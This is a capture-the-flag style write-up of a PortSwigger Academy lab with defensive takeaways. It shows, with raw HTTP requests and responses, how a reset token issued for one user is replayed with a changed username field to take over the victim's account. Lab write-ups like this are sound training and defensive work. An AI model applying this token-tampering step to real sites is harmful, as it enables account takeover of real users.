# Password reset broken logic

<!-- brain:report -->
- **Platform** PortSwigger Web Security Academy
- **Source status** Documented

## Report overview

The reset flow accepted the account name from the request that submitted the
token. The token was issued for `wiener`, and replaying it with
`username=carlos` changed Carlos's password. The server returned a redirect to
`/`, and the recorded sign-in as Carlos reached his account page.

## Defensive takeaways

- Bind the reset token to the account it was issued for. Ignore a username,
  email or account identifier supplied with the reset submission.
- Make tokens single-use, short-lived and unpredictable. Invalidate the token
  after the password changes.
- Return the same public response for a valid, expired or mismatched token so
  the flow does not confirm which value failed.

## Defensive references

- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
- [Burp Suite HTTP history for traffic review](../../../../defensive/tools/burp-http-history.md)

<!-- /brain:report -->

> This lab's password reset functionality is vulnerable. To solve the lab,
> reset Carlos's password then log in and access his "My account" page.
>
> Your credentials: `wiener:peter`
>
> Victim's username: `carlos`

---

## Map the reset flow

### Request a reset for the attacker account

Submit `wiener` on the forgot-password page. The application sends an email
with a link that contains `temp-forgot-password-token`.

```http
POST /forgot-password HTTP/1.1

username=wiener
```

### Open the reset link

The link loads a form that posts the token, the username and the new password
twice.

```http
POST /forgot-password?temp-forgot-password-token=czimslsj2858k534klnqgczueixjuzmt HTTP/1.1

temp-forgot-password-token=czimslsj2858k534klnqgczueixjuzmt&username=wiener&new-password-1=1234&new-password-2=1234
```

### The request names the account

The token is the secret. The `username` field beside it is client-controlled.
If the server reads that field instead of the account bound to the token, a
token issued to one account can reset another account's password.

## Replay the token for Carlos

Request a fresh reset link for `wiener` and keep the form open. Change
`username` to `carlos`, set a new password and submit the request with the
token from the attacker email.

```http
POST /forgot-password?temp-forgot-password-token=m1dkrj0jcch2nejldsl5sb2jgiyssf6v HTTP/1.1

temp-forgot-password-token=m1dkrj0jcch2nejldsl5sb2jgiyssf6v&username=carlos&new-password-1=hacked&new-password-2=hacked
```

**Output**

```http
HTTP/1.1 302 Found
Location: /
X-Frame-Options: SAMEORIGIN
Content-Encoding: gzip
Connection: close
Content-Length: 0
```

The server accepted the `carlos` username with the token and redirected to the
home page. The response did not report an error.

## Sign in as Carlos

Use the new password with the victim username. The account page returned the
victim's details.

```text
My Account

Your username is: carlos

Your email is: carlos@carlos-montoya.net
```

## Lab completion

The new password opened Carlos's account page and completed the lab.

## Related notes

- [Password reset and change flaws](../../../techniques/creds/password-reset-flaws.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)
- [Credential exposure prevention](../../../../defensive/techniques/secret-handling.md)
- [Login query security review](../../../../defensive/playbooks/login-query-review.md)
